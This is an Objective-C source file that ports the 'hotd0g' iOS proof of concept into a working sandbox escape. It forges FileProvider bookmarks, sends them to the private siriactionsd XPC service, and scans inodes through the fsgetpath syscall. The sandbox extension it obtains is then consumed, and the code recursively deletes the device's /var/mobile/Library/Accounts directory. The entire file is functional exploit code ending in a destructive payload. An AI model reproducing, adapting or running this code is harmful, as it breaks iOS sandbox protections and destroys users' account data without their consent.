//
//  HotdogShim.m
//  hotd0g 注入版核心（移植自 lostfnm/hotd0g PoC，GPLv3）
//
//  攻击链（见 https://github.com/lostfnm/hotd0g ）：
//    1. siriactionsd 的 resolveBookmarkData: 无访问检查 → 任意 App 可让它解析书签
//    2. blob（HMAC）不被校验 → 保留真实 blob，换 provider/item 照样解析
//    3. LocalStorage provider 的 fid=<inode> 命名空间 → 覆盖 /private/var/mobile/Library
//    4. fsgetpath 系统调用（557）不受沙箱过滤 → 扫 inode 表得到目标 inode
//    5. 消费返回的沙箱扩展 → 进程级获得目标路径读写 → 删除
//

#import "HotdogShim.h"
#import <dlfcn.h>
#import <dirent.h>
#import <sys/stat.h>
#import <unistd.h>
#import <errno.h>
#import <fcntl.h>
#import <sys/utsname.h>
#import <sys/syscall.h>
#import <sys/mount.h>
#import <sys/param.h>
#import <libkern/OSByteOrder.h>
#import <objc/message.h>

// initWithMachServiceName:options: 在 iOS SDK 标记 API_UNAVAILABLE，运行时存在，走 objc_msgSend
@interface NSXPCConnection (HotdogPrivate)
+ (NSXPCConnection *)hd_connectionWithMachServiceName:(NSString *)name options:(NSXPCConnectionOptions)options;
@end

@implementation NSXPCConnection (HotdogPrivate)
+ (NSXPCConnection *)hd_connectionWithMachServiceName:(NSString *)name options:(NSXPCConnectionOptions)options {
    NSXPCConnection *conn = [NSXPCConnection alloc];
    typedef id (*InitFn)(id, SEL, NSString *, NSXPCConnectionOptions);
    InitFn fn = (InitFn)objc_msgSend;
    return fn(conn, sel_registerName("initWithMachServiceName:options:"), name, options);
}
@end

@class FPSandboxingURLWrapper;

extern int64_t sandbox_extension_consume(const char *token);
extern int sandbox_extension_release(int64_t handle);

// 注意：回复必须是三个参数 (wrapper, bookmark, error)，签名不匹配会得到
// 误导性的 4097/INTERRUPTED 错误。wrapper 通过 KVC 取值。
@protocol HDVoiceShortcuts <NSObject>
- (void)getVoiceShortcutsWithCompletion:(void (^)(NSArray *shortcuts, NSError *error))completion;
- (void)resolveBookmarkData:(NSData *)data
                 completion:(void (^)(FPSandboxingURLWrapper *wrapper, NSData *bookmark, NSError *error))completion;
@end

static NSString * const kSiriactionsService = @"com.apple.siri.VoiceShortcuts.xpc";
static NSString * const kLocalStorageProvider = @"com.apple.FileProvider.LocalStorage";
static NSString * const kTargetPath          = @"/private/var/mobile/Library/Accounts";

#pragma mark - 日志与状态

static void (^gStatus)(NSString *) = nil;
static void (^gLog)(NSString *) = nil;

void hd_set_status(void (^status)(NSString *msg)) { gStatus = [status copy]; }
void hd_set_logger(void (^logger)(NSString *line)) { gLog = [logger copy]; }

static void S(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    NSLog(@"[hotdog] %@", line);
    if (gLog) gLog(line);
}

static void Status(NSString *msg) {
    if (gStatus) gStatus(msg);
}

#pragma mark - 私有框架加载

static void LoadFrameworks(void) {
    const char *paths[] = {
        "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
        "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
        "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
        "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
        "/System/Library/Frameworks/FileProvider.framework/FileProvider",
    };
    for (int i = 0; i < 5; i++) {
        void *h = dlopen(paths[i], RTLD_NOW);
        S(@"dlopen %s -> %s", strrchr(paths[i], '/') + 1, h ? "ok" : dlerror());
    }
}

#pragma mark - siriactionsd 连接

static id gConn = nil;
static id gProxy = nil;
static NSLock *gConnectLock = nil;

static BOOL HDConnect(void) {
    if (!gConnectLock) gConnectLock = [NSLock new];
    [gConnectLock lock];
    if (gProxy && gConn) { [gConnectLock unlock]; return YES; }
    LoadFrameworks();

    Protocol *real = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    S(@"interface: %@", real ? @"REAL VCVoiceShortcutManagerXPCInterface" : @"fallback local protocol");

    gConn = [NSXPCConnection hd_connectionWithMachServiceName:kSiriactionsService options:0];
    NSXPCInterface *ifc = real ? [NSXPCInterface interfaceWithProtocol:real]
                               : [NSXPCInterface interfaceWithProtocol:@protocol(HDVoiceShortcuts)];
    [gConn setRemoteObjectInterface:ifc];
    [gConn setInterruptionHandler:^{ S(@"!! INTERRUPTED"); }];
    [gConn setInvalidationHandler:^{ S(@"!! INVALIDATED"); }];
    [gConn resume];
    S(@"xpc connect %@ -> resumed", kSiriactionsService);

    gProxy = [gConn remoteObjectProxyWithErrorHandler:^(NSError *e) {
        S(@"proxy error: %@ %ld %@", e.domain, (long)e.code, e.localizedDescription ?: @"");
    }];

    // 控制调用：如果这个都不回复，后面的一切都无意义
    __block BOOL replied = NO;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [gProxy getVoiceShortcutsWithCompletion:^(NSArray *shortcuts, NSError *error) {
        replied = YES;
        S(@"CONTROL getVoiceShortcuts -> count=%lu error=%@",
          (unsigned long)shortcuts.count, error ? [NSString stringWithFormat:@"%ld", (long)error.code] : @"none");
        dispatch_semaphore_signal(sem);
    }];
    BOOL ok = (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 8 * NSEC_PER_SEC)) == 0) && replied;
    if (!ok) S(@"CONTROL getVoiceShortcuts -> NO REPLY within 8s");
    [gConnectLock unlock];
    return ok;
}

#pragma mark - 同步书签解析（漏洞点）

static BOOL ResolveOnce(NSData *bm, NSString **outURL, NSData **outScope,
                        NSString **outErr, NSTimeInterval timeout) {
    if (!gProxy) { if (outErr) *outErr = @"no proxy"; return NO; }
    __block NSString *url = nil, *err = nil;
    __block NSData *scope = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [gProxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *b, NSError *e) {
        id wo = (id)w;
        if (wo) {
            @try {
                scope = [wo valueForKey:@"scope"];
                url = [[wo valueForKey:@"url"] path];
            } @catch (NSException *ex) {
                err = ex.reason;
            }
        }
        if (e) err = [NSString stringWithFormat:@"%@ %ld %@", e.domain, (long)e.code, e.localizedDescription ?: @""];
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW,
            (int64_t)(timeout * NSEC_PER_SEC))) != 0) {
        if (outErr) *outErr = [NSString stringWithFormat:@"no reply within %.2fs", timeout];
        return NO;
    }
    if (outURL) *outURL = url;
    if (outScope) *outScope = scope;
    if (outErr) *outErr = err;
    return scope.length > 0;
}

static int64_t ConsumeScope(NSData *scope) {
    if (!scope.length) return -1;
    NSMutableData *z = [scope mutableCopy];
    char nul = 0;
    [z appendBytes:&nul length:1];
    int64_t h = sandbox_extension_consume((const char *)z.bytes);
    S(@"sandbox_extension_consume(%lu B) -> %lld", (unsigned long)scope.length, h);
    return h;
}

static NSString *TokenClass(NSData *token) {
    NSString *s = [[NSString alloc] initWithData:token encoding:NSASCIIStringEncoding];
    if (!s) {
        NSMutableString *m = [NSMutableString string];
        const unsigned char *b = token.bytes;
        for (NSUInteger i = 0; i < token.length; i++)
            [m appendFormat:@"%c", (b[i] >= 0x20 && b[i] < 0x7f) ? b[i] : '.'];
        s = m;
    }
    if ([s containsString:@"com.apple.app-sandbox.read-write"]) return @"read-write";
    if ([s containsString:@"com.apple.app-sandbox.read"])       return @"read";
    if ([s containsString:@"com.apple.security.exception"])      return @"exception";
    return @"unknown";
}

static NSData *BookmarkFor(NSString *path, NSString **outErr) {
    NSError *e = nil;
    NSData *bm = [[NSURL fileURLWithPath:path] bookmarkDataWithOptions:0
                                       includingResourceValuesForKeys:nil
                                                        relativeToURL:nil error:&e];
    if (!bm.length && outErr)
        *outErr = [NSString stringWithFormat:@"%@ %ld", e.domain, (long)e.code];
    return bm;
}

#pragma mark - 书签二进制结构（移植自 PoC）

static uint32_t BMRead32(NSData *d, NSUInteger off, BOOL *ok) {
    if (off + 4 > d.length) { *ok = NO; return 0; }
    uint32_t v = 0;
    [d getBytes:&v range:NSMakeRange(off, 4)];
    return OSSwapLittleToHostInt32(v);
}

/// Record offset for a TOC key, or UINT32_MAX. Walks the whole TOC chain.
static uint32_t BMKeyOffset(NSData *bm, NSUInteger hdr, uint32_t key) {
    BOOL ok = YES;
    uint32_t tocOff = BMRead32(bm, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next  = BMRead32(bm, t + 12, &ok);
        uint32_t count = BMRead32(bm, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(bm, e, &ok);
            uint32_t o = BMRead32(bm, e + 4, &ok);
            if (!ok) break;
            if (k == key) return o;
        }
        tocOff = next;
    }
    return UINT32_MAX;
}

static uint32_t BMAppend(NSMutableData *body, uint32_t type, const void *data, uint32_t len) {
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    uint32_t off = (uint32_t)body.length;
    uint32_t l = OSSwapHostToLittleInt32(len), t = OSSwapHostToLittleInt32(type);
    [body appendBytes:&l length:4];
    [body appendBytes:&t length:4];
    if (len) [body appendBytes:data length:len];
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    return off;
}

static uint32_t BMEmit(NSData *src, NSUInteger hdr, uint32_t oldOff,
                       NSMutableData *body, NSMutableDictionary *memo,
                       uint32_t leafOldOff, NSData *leafReplacement,
                       uint32_t leafType, BOOL *bad) {
    if (*bad) return 0;
    if (oldOff == leafOldOff && leafReplacement) {
        return BMAppend(body, leafType, leafReplacement.bytes, (uint32_t)leafReplacement.length);
    }
    NSNumber *seen = memo[@(oldOff)];
    if (seen) return seen.unsignedIntValue;

    BOOL ok = YES;
    NSUInteger base = hdr + oldOff;
    uint32_t len  = BMRead32(src, base, &ok);
    uint32_t type = BMRead32(src, base + 4, &ok);
    if (!ok || base + 8 + len > src.length) { *bad = YES; return 0; }

    uint32_t newOff;
    if (type == 0x0601) {
        NSMutableArray *children = [NSMutableArray array];
        for (uint32_t i = 0; i + 4 <= len; i += 4) {
            uint32_t c = BMRead32(src, base + 8 + i, &ok);
            if (!ok) { *bad = YES; return 0; }
            [children addObject:@(BMEmit(src, hdr, c, body, memo, leafOldOff, leafReplacement,
                                        leafType, bad))];
            if (*bad) return 0;
        }
        NSMutableData *offs = [NSMutableData data];
        for (NSNumber *n in children) {
            uint32_t v = OSSwapHostToLittleInt32(n.unsignedIntValue);
            [offs appendBytes:&v length:4];
        }
        newOff = BMAppend(body, 0x0601, offs.bytes, (uint32_t)offs.length);
    } else {
        newOff = BMAppend(body, type, (const uint8_t *)src.bytes + base + 8, len);
    }
    memo[@(oldOff)] = @(newOff);
    return newOff;
}

/// 完整重建书签，替换（或删除）一个 TOC 键的记录。键 0x2070 = FileProvider 标识。
static NSData *RebuildWithKey(NSData *src, uint32_t key, NSData *newRec,
                              uint32_t newType, BOOL drop, NSString **err) {
    BOOL ok = YES;
    uint32_t hdr = BMRead32(src, 12, &ok);
    if (!ok || hdr < 16 || hdr > src.length) { if (err) *err = @"bad header"; return nil; }
    uint32_t targetOff = BMKeyOffset(src, hdr, key);
    if (targetOff == UINT32_MAX && drop) {
        if (err) *err = [NSString stringWithFormat:@"key 0x%04x absent", key];
        return nil;
    }

    NSMutableArray *tocIDs = [NSMutableArray array], *tocEntries = [NSMutableArray array];
    uint32_t tocOff = BMRead32(src, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t tid = BMRead32(src, t + 8, &ok), next = BMRead32(src, t + 12, &ok);
        uint32_t count = BMRead32(src, t + 16, &ok);
        if (!ok || count > 256) { if (err) *err = @"bad TOC"; return nil; }
        NSMutableArray *ents = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(src, e, &ok), o = BMRead32(src, e + 4, &ok);
            if (!ok) { if (err) *err = @"bad TOC entry"; return nil; }
            if (drop && k == key) continue;
            [ents addObject:@[@(k), @(o)]];
        }
        [tocIDs addObject:@(tid)];
        [tocEntries addObject:ents];
        tocOff = next;
    }
    if (!tocIDs.count) { if (err) *err = @"no TOC"; return nil; }
    if (targetOff == UINT32_MAX && newRec) {
        NSMutableArray *primary = tocEntries[0];
        if (primary.count >= 256) { if (err) *err = @"primary TOC full"; return nil; }
        [primary addObject:@[@(key), @(UINT32_MAX)]];
    }

    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0;
    [body appendBytes:&zero length:4];
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray *newEntries = [NSMutableArray array];
    for (NSArray *ents in tocEntries) {
        NSMutableArray *ne = [NSMutableArray array];
        for (NSArray *kv in ents) {
            uint32_t k = [kv[0] unsignedIntValue], o = [kv[1] unsignedIntValue];
            uint32_t n = BMEmit(src, hdr, o, body, memo,
                                newRec ? targetOff : UINT32_MAX, newRec, newType, &bad);
            if (bad) { if (err) *err = @"record walk failed"; return nil; }
            [ne addObject:@[@(k), @(n)]];
        }
        [newEntries addObject:ne];
    }

    NSMutableArray *tocOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < newEntries.count; i++) {
        while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
        [tocOffsets addObject:@(body.length)];
        NSArray *ne = newEntries[i];
        uint32_t count = (uint32_t)ne.count, size = 20 + count * 12 - 8;
        uint32_t magic = 0xfffffffe, tid = [tocIDs[i] unsignedIntValue], next = 0, v;
        v = OSSwapHostToLittleInt32(size);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(magic); [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(tid);   [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(next);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(count); [body appendBytes:&v length:4];
        for (NSArray *kv in ne) {
            v = OSSwapHostToLittleInt32([kv[0] unsignedIntValue]); [body appendBytes:&v length:4];
            v = OSSwapHostToLittleInt32([kv[1] unsignedIntValue]); [body appendBytes:&v length:4];
            v = 0; [body appendBytes:&v length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tocOffsets.count; i++) {
        uint32_t nextOff = OSSwapHostToLittleInt32([tocOffsets[i + 1] unsignedIntValue]);
        [body replaceBytesInRange:NSMakeRange([tocOffsets[i] unsignedIntValue] + 12, 4)
                        withBytes:&nextOff length:4];
    }
    uint32_t firstTOC = OSSwapHostToLittleInt32([tocOffsets[0] unsignedIntValue]);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&firstTOC length:4];

    NSMutableData *outBM = [NSMutableData dataWithBytes:src.bytes length:hdr];
    [outBM appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)outBM.length);
    [outBM replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return outBM;
}

/// 原始字节 of the record a TOC key points at, with its type.
static NSData *BMRecordFor(NSData *bm, uint32_t key, uint32_t *outType) {
    BOOL ok = YES;
    uint32_t hdr = BMRead32(bm, 12, &ok);
    if (!ok) return nil;
    uint32_t off = BMKeyOffset(bm, hdr, key);
    if (off == UINT32_MAX) return nil;
    NSUInteger base = hdr + off;
    uint32_t len  = BMRead32(bm, base, &ok);
    uint32_t type = BMRead32(bm, base + 4, &ok);
    if (!ok || base + 8 + len > bm.length) return nil;
    if (outType) *outType = type;
    return [bm subdataWithRange:NSMakeRange(base + 8, len)];
}

#pragma mark - 引导授权 + carrier 书签（全自动种子）

static BOOL HDGrantPath(NSString *path) {
    struct stat st;
    if (lstat(path.fileSystemRepresentation, &st) != 0) {
        S(@"grant: cannot lstat %@ (errno=%d)", path, errno);
        return NO;
    }
    NSString *e = nil;
    NSData *bm = BookmarkFor(path, &e);
    if (!bm.length) { S(@"grant: bookmark failed: %@", e ?: @"?"); return NO; }
    NSString *url = nil, *xerr = nil;
    NSData *sc = nil;
    if (!ResolveOnce(bm, &url, &sc, &xerr, 8)) {
        S(@"grant: resolve failed: %@", xerr ?: @"?");
        return NO;
    }
    if (!sc.length) { S(@"grant: no scope token (%@)", xerr ?: @"?"); return NO; }
    S(@"grant: token class=%@ url=%@", TokenClass(sc), url ?: @"?");
    ConsumeScope(sc);
    return YES;
}

static NSData *gCarrierBM = nil;
static NSString *gBlob = nil, *gDom = nil;

static BOOL FPCarrierGet(NSData **outBM, NSString **outBlob, NSString **outDom) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        // 第一步：路径书签引导授权 Mobile Documents（siriactionsd 有 Library 权限）
        if (!HDGrantPath(@"/private/var/mobile/Library/Mobile Documents")) return;
        // 第二步：给 iCloud Drive 根目录（FileProvider 支撑）生成真实书签 → 提取真实 fp blob
        NSString *e = nil;
        NSData *b = BookmarkFor(@"/private/var/mobile/Library/Mobile Documents/com~apple~CloudDocs", &e);
        if (!b.length) { S(@"carrier: bookmark failed: %@", e ?: @"?"); return; }
        NSData *rec = BMRecordFor(b, 0x2070, NULL);
        NSString *fpid = rec ? [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding] : nil;
        NSArray *p = [fpid componentsSeparatedByString:@"/"];
        if (p.count >= 4) {
            gCarrierBM = b;
            gBlob = p[1];
            gDom = p[3];
        }
        S(@"carrier: blob=%@ dom=%@", gBlob ?: @"?", gDom ?: @"?");
        S(@"carrier: fpid=%@", fpid ?: @"?");
    });
    if (!gCarrierBM) return NO;
    if (outBM) *outBM = gCarrierBM;
    if (outBlob) *outBlob = gBlob;
    if (outDom) *outDom = gDom;
    return YES;
}

#pragma mark - fsgetpath 系统调用与 inode 扫描

#ifndef SYS_fsgetpath
#define SYS_fsgetpath 557
#endif

/// fsgetpath(buf, buflen, fsid*, objid) -> length, or -1/errno.
static long FsGetPath(char *buf, size_t len, fsid_t fsid, uint64_t objid) {
    return syscall(SYS_fsgetpath, buf, len, &fsid, objid);
}

static NSDictionary<NSString *, NSNumber *> *HDSweepOnce(void) {
    NSMutableDictionary<NSString *, NSNumber *> *m = [NSMutableDictionary dictionary];
    struct statfs sfs;
    if (statfs("/private/var/mobile", &sfs) != 0) {
        S(@"inode sweep: statfs failed");
        return m;
    }
    fsid_t fsid = sfs.f_fsid;
    char buf[PATH_MAX];
    NSDate *t0 = [NSDate date];
    unsigned long long tried = 0, resolved = 0;
    for (unsigned long long ino = 1; ino <= 1200000; ino++) {
        if (-[t0 timeIntervalSinceNow] > 10.0) break;
        tried++;
        if (FsGetPath(buf, sizeof(buf), fsid, ino) < 0) continue;
        resolved++;
        NSString *p = @(buf);
        if (!p.length) continue;
        m[p] = @(ino);
        // fsgetpath 报 /private/var/...；调用方常用 /var/... 拼写
        if ([p hasPrefix:@"/private"]) m[[p substringFromIndex:8]] = @(ino);
        else m[[@"/private" stringByAppendingString:p]] = @(ino);
    }
    S(@"inode sweep: %llu tried, %llu resolved, map=%lu paths",
      tried, resolved, (unsigned long)m.count);
    if (!m[kTargetPath]) S(@"WARN: %@ not in sweep map (will walk)", kTargetPath);
    return [m copy];
}

static NSDictionary<NSString *, NSNumber *> *InoMap(void) {
    static dispatch_once_t once;
    static NSDictionary<NSString *, NSNumber *> *m;
    dispatch_once(&once, ^{
        m = HDSweepOnce();
    });
    return m;
}

#pragma mark - fid=<inode> 授权与目录下钻

static NSDictionary *ProbeProvider(NSString *prov, NSString *domOverride, NSString *item,
                                   NSTimeInterval timeout) {
    NSData *bm = nil; NSString *blob = nil, *dom = nil;
    if (!FPCarrierGet(&bm, &blob, &dom))
        return @{ @"state": @"error", @"error": @"no carrier bookmark" };
    // nil = 沿用 carrier domain；@"" = 真正的空 domain（序列化为 provider//item）
    if (domOverride != nil) dom = domOverride;
    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, prov, dom, item];
    NSString *er = nil;
    NSData *forged = RebuildWithKey(bm, 0x2070,
                                    [fpid dataUsingEncoding:NSUTF8StringEncoding], 0x0101, NO, &er);
    if (!forged)
        return @{ @"state": @"error", @"error": er ?: @"rebuild failed" };
    NSString *u = nil, *err = nil;
    NSData *sc = nil;
    if (!ResolveOnce(forged, &u, &sc, &err, timeout))
        return @{ @"state": @"error", @"error": err ?: @"?" };
    if (!sc.length)
        return @{ @"state": @"error", @"error": @"no scope token" };
    ConsumeScope(sc);
    return @{ @"state": @"granted", @"path": u ?: @"",
              @"tokenClass": TokenClass(sc),
              @"writable": @(u.length ? (access(u.fileSystemRepresentation, W_OK) == 0) : NO) };
}

/// 通过 LocalStorage 的 fid= 命名空间授权一个 inode。scope 在 ProbeProvider 内消费，
/// 成功后该路径进程级可访问。
static NSDictionary *GrantFid(unsigned long long ino) {
    return ProbeProvider(kLocalStorageProvider, @"",
                         [NSString stringWithFormat:@"fid=%llu", ino], 8);
}

static unsigned long long WalkInode(NSString *path) {
    NSDictionary<NSString *, NSNumber *> *map = InoMap();
    NSNumber *known = map[path];
    if (known) return known.unsignedLongLongValue;

    NSArray<NSString *> *comps = path.pathComponents;   // "/","private","var","mobile",...
    NSString *anchor = nil;
    unsigned long long anchorIno = 0;
    NSUInteger anchorIdx = 0;

    // 扫描图里最深的祖先
    for (NSInteger i = (NSInteger)comps.count - 1; i >= 1; i--) {
        NSString *a = [NSString pathWithComponents:
                       [comps subarrayWithRange:NSMakeRange(0, (NSUInteger)i)]];
        NSNumber *n = map[a];
        if (n) { anchor = a; anchorIno = n.unsignedLongLongValue; anchorIdx = (NSUInteger)i; break; }
    }
    // 数据卷 home 引导：inode 1..512 里找 /private/var/mobile 或 /private/var
    if (!anchor) {
        for (NSString *boot in @[@"/private/var/mobile", @"/private/var"]) {
            if (![path hasPrefix:boot]) continue;
            for (unsigned long long i = 1; i <= 512; i++) {
                NSDictionary *r = GrantFid(i);
                if ([r[@"state"] isEqualToString:@"granted"] &&
                    [r[@"path"] isEqualToString:boot]) {
                    anchor = boot;
                    anchorIno = i;
                    anchorIdx = boot.pathComponents.count;
                    S(@"walk bootstrap: ino=%llu -> %@", i, boot);
                    break;
                }
            }
            if (anchor) break;
        }
    }
    if (!anchor) { S(@"walk: no anchor"); return 0; }

    unsigned long long curIno = anchorIno;
    NSString *curPath = anchor;
    for (NSUInteger i = anchorIdx; i < comps.count; i++) {
        NSString *want = comps[i];
        if (![GrantFid(curIno)[@"state"] isEqualToString:@"granted"]) {
            S(@"walk: grant failed at %@", curPath);
            return 0;
        }
        DIR *d = opendir(curPath.fileSystemRepresentation);
        if (!d) { S(@"walk: opendir %@ failed (errno=%d)", curPath, errno); return 0; }
        unsigned long long next = 0;
        struct dirent *e;
        while ((e = readdir(d))) {
            if (!strcmp(e->d_name, want.fileSystemRepresentation)) { next = e->d_ino; break; }
        }
        closedir(d);
        if (!next) { S(@"walk: %@ not found in %@", want, curPath); return 0; }
        curIno = next;
        curPath = [curPath stringByAppendingPathComponent:want];
    }
    S(@"walk: %@ -> ino=%llu", path, curIno);
    return curIno;
}

#pragma mark - 删除

static BOOL DeleteRecursively(NSString *path) {
    NSFileManager *fm = [NSFileManager defaultManager];
    BOOL isDir = NO;
    if (![fm fileExistsAtPath:path isDirectory:&isDir]) return YES;   // 已不存在
    if (!isDir) {
        NSError *e = nil;
        if (![fm removeItemAtPath:path error:&e])
            S(@"unlink %@ failed: %@", path, e.localizedDescription ?: @"?");
        return ![fm fileExistsAtPath:path];
    }
    NSArray *sub = [fm contentsOfDirectoryAtPath:path error:nil];
    for (NSString *s in sub ?: @[]) {
        if ([s isEqualToString:@"."] || [s isEqualToString:@".."]) continue;
        DeleteRecursively([path stringByAppendingPathComponent:s]);
    }
    NSError *e = nil;
    if (![fm removeItemAtPath:path error:&e])
        S(@"rmdir %@ failed: %@", path, e.localizedDescription ?: @"?");
    return ![fm fileExistsAtPath:path];
}

#pragma mark - 主流程

void hd_prewarm(void) {
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_UTILITY, 0), ^{
        HDConnect();
        (void)InoMap();   // 提前扫好 inode 表，点击时免等待
    });
}

NSString *hd_delete_accounts(void) {
    Status(@"连接 siriactionsd…");
    if (!HDConnect()) return @"❌ 连接 siriactionsd 失败（控制调用无回复）";

    Status(@"引导授权 Mobile Documents…");
    if (!HDGrantPath(@"/private/var/mobile/Library/Mobile Documents"))
        return @"❌ 引导授权失败（该 iOS 版本可能已修复 hotd0g）";

    Status(@"生成 carrier 书签…");
    NSData *bm = nil; NSString *blob = nil, *dom = nil;
    if (!FPCarrierGet(&bm, &blob, &dom))
        return @"❌ carrier 书签失败：请在 设置→Apple ID→iCloud 里开启 iCloud Drive（一次即可）";

    Status(@"扫描 inode 表（最长 10 秒）…");
    NSNumber *ino = InoMap()[kTargetPath];
    if (!ino) {
        struct stat st;
        if (lstat(kTargetPath.fileSystemRepresentation, &st) == 0) ino = @(st.st_ino);
    }
    if (!ino) {
        Status(@"inode 未命中，目录下钻定位…");
        unsigned long long walked = WalkInode(kTargetPath);
        if (walked) ino = @(walked);
    }
    if (!ino) return @"❌ 无法定位 /var/mobile/Library/Accounts 的 inode";
    S(@"inode(%@) = %@", kTargetPath, ino);

    Status(@"申请 fid= 沙箱扩展…");
    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/%@//fid=%@", blob, kLocalStorageProvider, ino];
    S(@"forged fpid: %@", fpid);
    NSString *e = nil;
    NSData *forged = RebuildWithKey(bm, 0x2070,
                                    [fpid dataUsingEncoding:NSUTF8StringEncoding], 0x0101, NO, &e);
    if (!forged) return [NSString stringWithFormat:@"❌ 书签重建失败: %@", e ?: @"?"];

    NSString *u = nil, *xerr = nil;
    NSData *sc = nil;
    if (!ResolveOnce(forged, &u, &sc, &xerr, 8))
        return [NSString stringWithFormat:@"❌ siriactionsd 解析失败: %@", xerr ?: @"?"];
    if (!sc.length) return [NSString stringWithFormat:@"❌ 无 scope 令牌: %@", xerr ?: @"?"];
    ConsumeScope(sc);
    S(@"granted: %@ token=%@", u ?: @"?", TokenClass(sc));

    Status(@"删除目标目录…");
    BOOL gone = DeleteRecursively(kTargetPath);
    if (gone) {
        S(@"✅ %@ 已删除", kTargetPath);
        return @"✅ 已删除 /var/mobile/Library/Accounts";
    }
    return @"❌ 删除失败（扩展可能是只读）";
}
